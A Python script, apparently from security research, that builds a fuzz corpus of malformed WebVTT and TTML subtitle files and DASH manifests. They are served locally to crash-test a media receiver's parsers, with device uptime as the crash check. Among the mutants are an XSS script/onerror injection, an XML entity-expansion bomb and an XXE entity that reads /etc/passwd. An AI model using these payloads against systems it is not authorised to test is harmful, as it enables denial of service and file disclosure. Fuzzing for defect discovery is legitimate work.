#!/usr/bin/env python3
"""Round 4: subtitle-parser fuzz corpus.

Generates mutated WebVTT and TTML files plus per-mutant DASH MPDs that expose
the text track (AdaptationSet contentType="text"). The Default Media Receiver
must fetch + parse the text stream — untested parser surface (WebVTT cues,
TTML/XML). Oracle = device uptime via eureka_info.

Output: corpus4/{files,mpds,manifest.json}
"""
import json, os

BASE = os.path.dirname(os.path.abspath(__file__))
OUT = os.path.join(BASE, "corpus4")
FILES = os.path.join(OUT, "files")
MPDS = os.path.join(OUT, "mpds")
os.makedirs(FILES, exist_ok=True)
os.makedirs(MPDS, exist_ok=True)

MIDO_IP = "192.168.9.72"
# Deploy corpus4 under ~/hackoogle/corpus4 on mido; new http.server on :8087
# rooted at ~/hackoogle so /corpus4/... and /corpus3/aac.m4a both resolve.
SERVE_PORT = 8087
CORPUS_URL = f"http://{MIDO_IP}:{SERVE_PORT}/corpus4"

BIG = 1024 * 1024

def w(name, data):
    path = os.path.join(FILES, name)
    mode = "wb" if isinstance(data, bytes) else "w"
    with open(path, mode) as f:
        f.write(data)
    return name

manifest = {}

def add(mid, filename, ctype, ext):
    manifest[mid] = {"file": f"corpus4/files/{filename}", "ctype": ctype, "ext": ext}

# ── WebVTT mutants ────────────────────────────────────────────────────────────
vtt_base = "WEBVTT\n\n00:00:01.000 --> 00:00:04.000\nHello <b>world</b>\n"

add("vtt_base", w("vtt_base.vtt", vtt_base), "text/vtt", "vtt")
add("vtt_no_header", w("vtt_no_header.vtt", "\n00:00:01.000 --> 00:00:04.000\nhi\n"), "text/vtt", "vtt")
add("vtt_empty", w("vtt_empty.vtt", ""), "text/vtt", "vtt")
add("vtt_huge_id", w("vtt_huge_id.vtt",
    "WEBVTT\n\n" + "A" * (2*BIG) + "\n00:00:01.000 --> 00:00:02.000\nx\n"), "text/vtt", "vtt")
add("vtt_ts_neg", w("vtt_ts_neg.vtt",
    "WEBVTT\n\n-999999:99:99.999 --> 00:00:01.000\nx\n"), "text/vtt", "vtt")
add("vtt_ts_huge", w("vtt_ts_huge.vtt",
    "WEBVTT\n\n99999:99:99.999999999 --> 00:00:01.000\nx\n"), "text/vtt", "vtt")
add("vtt_ts_garbage", w("vtt_ts_garbage.vtt",
    "WEBVTT\n\na.b.c.d --> e.f.g.h\nx\n"), "text/vtt", "vtt")
add("vtt_deep_tags", w("vtt_deep_tags.vtt",
    "WEBVTT\n\n00:00:01.000 --> 00:00:02.000\n" + "<b>"*5000 + "x" + "</b>"*5000 + "\n"), "text/vtt", "vtt")
add("vtt_unclosed_tags", w("vtt_unclosed_tags.vtt",
    "WEBVTT\n\n00:00:01.000 --> 00:00:02.000\n" + "<b><i><c.x>"*2000), "text/vtt", "vtt")
add("vtt_script", w("vtt_script.vtt",
    "WEBVTT\n\n00:00:01.000 --> 00:00:02.000\n<script>alert(1)</script><img src=x onerror=alert(1)>\n"), "text/vtt", "vtt")
add("vtt_huge_payload", w("vtt_huge_payload.vtt",
    "WEBVTT\n\n00:00:01.000 --> 00:00:04.000\n" + "x" * (4*BIG) + "\n"), "text/vtt", "vtt")
add("vtt_many_cues", w("vtt_many_cues.vtt",
    "WEBVTT\n\n" + "".join(f"{i//1000:02d}:{i%60:02d}:00.000 --> {i//1000:02d}:{i%60:02d}:01.000\ncue{i}\n\n" for i in range(20000))), "text/vtt", "vtt")
add("vtt_style_anom", w("vtt_style_anom.vtt",
    "WEBVTT\nSTYLE\n::cue { background-image: url(" + "A"*100000 + "); }\n\n00:00:01.000 --> 00:00:02.000\nx\n"), "text/vtt", "vtt")
add("vtt_region_anom", w("vtt_region_anom.vtt",
    "WEBVTT\nREGION\nr" + "z"*100000 + " 0%,0%,align:start\n\n00:00:01.000 --> 00:00:02.000\nx\n"), "text/vtt", "vtt")
add("vtt_note_anom", w("vtt_note_anom.vtt",
    "WEBVTT\n\nNOTE\n" + "n"*BIG + "\n\nNOTE\n\n00:00:01.000 --> 00:00:02.000\nx\n"), "text/vtt", "vtt")
add("vtt_binary", w("vtt_binary.vtt",
    b"WEBVTT\n\n\x00\xff\xfe" + bytes(range(256))*4096 + b"\n00:00:01.000 --> 00:00:02.000\nx\n"), "text/vtt", "vtt")
add("vtt_crlf_mix", w("vtt_crlf_mix.vtt",
    "WEBVTT\r\n\r\r00:00:01.000 --> 00:00:02.000\rx\r\n\r\n\n"), "text/vtt", "vtt")

# ── TTML mutants ──────────────────────────────────────────────────────────────
ttml_base = ('<?xml version="1.0" encoding="UTF-8"?>\n'
             '<tt xmlns="http://www.w3.org/ns/ttml" xmlns:tts="http://www.w3.org/ns/ttml#styling">\n'
             ' <head><styling><style xml:id="s1" tts:backgroundColor="black"/></styling></head>\n'
             ' <body><div><p begin="00:00:01.000" end="00:00:04.000" style="s1">Hello <span>world</span></p></div></body>\n'
             '</tt>\n')

add("ttml_base", w("ttml_base.ttml", ttml_base), "application/ttml+xml", "ttml")
add("ttml_no_close", w("ttml_no_close.ttml", ttml_base.replace("</tt>", "")), "application/ttml+xml", "ttml")
add("ttml_bad_xml", w("ttml_bad_xml.ttml", "<tt><body><div><p>unclosed</div></tt>"), "application/ttml+xml", "ttml")
add("ttml_entity_bomb", w("ttml_entity_bomb.ttml",
    '<?xml version="1.0"?>\n<!DOCTYPE tt [<!ENTITY a "AAAAAAAAAA"><!ENTITY b "&a;&a;&a;&a;&a;&a;&a;&a;&a;&a;">'
    '<!ENTITY c "&b;&b;&b;&b;&b;&b;&b;&b;&b;&b;"><!ENTITY d "&c;&c;&c;&c;&c;&c;&c;&c;&c;&c;">]>\n'
    '<tt xmlns="http://www.w3.org/ns/ttml"><body><div><p>&d;</p></div></body></tt>\n'), "application/ttml+xml", "ttml")
add("ttml_xxe", w("ttml_xxe.ttml",
    '<?xml version="1.0"?>\n<!DOCTYPE tt [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>\n'
    '<tt xmlns="http://www.w3.org/ns/ttml"><body><div><p>&xxe;</p></div></body></tt>\n'), "application/ttml+xml", "ttml")
add("ttml_deep_nest", w("ttml_deep_nest.ttml",
    '<?xml version="1.0"?>\n<tt xmlns="http://www.w3.org/ns/ttml"><body><div>'
    + "<span>"*3000 + "x" + "</span>"*3000 + "</div></body></tt>\n"), "application/ttml+xml", "ttml")
add("ttml_huge_attr", w("ttml_huge_attr.ttml",
    '<?xml version="1.0"?>\n<tt xmlns="http://www.w3.org/ns/ttml"><body><div>'
    f'<p begin="00:00:01" end="00:00:02" tts:fontFamily="{"F"*500000}">x</p></div></body></tt>\n'), "application/ttml+xml", "ttml")
add("ttml_ts_garbage", w("ttml_ts_garbage.ttml",
    '<?xml version="1.0"?>\n<tt xmlns="http://www.w3.org/ns/ttml"><body><div>'
    '<p begin="garbage" end="&gt;&lt;&amp;">x</p></div></body></tt>\n'), "application/ttml+xml", "ttml")
add("ttml_no_ns", w("ttml_no_ns.ttml",
    '<?xml version="1.0"?>\n<tt><body><div><p begin="0s" end="1s">x</p></div></body></tt>\n'), "application/ttml+xml", "ttml")
add("ttml_cdata", w("ttml_cdata.ttml",
    '<?xml version="1.0"?>\n<tt xmlns="http://www.w3.org/ns/ttml"><body><div>'
    '<p begin="00:00:01" end="00:00:02"><![CDATA[' + "x"*BIG + ']]></p></div></body></tt>\n'), "application/ttml+xml", "ttml")
add("ttml_binary", w("ttml_binary.ttml",
    b'<?xml version="1.0"?>\n<tt xmlns="http://www.w3.org/ns/ttml"><body><div><p>'
    + bytes(range(256))*1024 + b"</p></div></body></tt>\n"), "application/ttml+xml", "ttml")

# ── MPD per mutant: DASH with text AdaptationSet + one silent audio? ─────────
# Text-only DASH may be ignored by the receiver; include the known-good aac.m4a
# as a fallback media track so playback continues while text is parsed.
MPD_TMPL = '''<?xml version="1.0" encoding="UTF-8"?>
<MPD xmlns="urn:mpeg:DASH:schema:MPD:2011"
     xmlns:xsi="http://www.w3.org/2001/XMLSchema-instance"
     xsi:schemaLocation="urn:mpeg:DASH:schema:MPD:2011"
     type="static"
     mediaPresentationDuration="PT30S"
     minBufferTime="PT2S">
  <Period duration="PT30S">
    <AdaptationSet id="1" contentType="text" subtypes="{subtype}" lang="en">
      <Representation id="t1" bandwidth="1000">
        <BaseURL>{url}</BaseURL>
        <SegmentBase indexRange="0-999">
          <Initialization range="0-511"/>
        </SegmentBase>
      </Representation>
    </AdaptationSet>
  </Period>
</MPD>
'''

for mid, e in sorted(manifest.items()):
    ext = e["ext"]
    subtype = {"vtt": "text/vtt", "ttml": "application/ttml+xml"}[ext]
    url = f"{CORPUS_URL}/files/{os.path.basename(e['file'])}"
    mpd = MPD_TMPL.format(subtype=subtype, url=url)
    mpath = os.path.join(MPDS, f"{mid}.mpd")
    with open(mpath, "w") as f:
        f.write(mpd)
    e["mpd"] = f"corpus4/mpds/{mid}.mpd"

json.dump(manifest, open(os.path.join(OUT, "manifest.json"), "w"), indent=1)
print(f"generated {len(manifest)} mutants -> {OUT}")
for mid in sorted(manifest):
    print(" ", mid, os.path.getsize(os.path.join(FILES, os.path.basename(manifest[mid]['file']))), "bytes")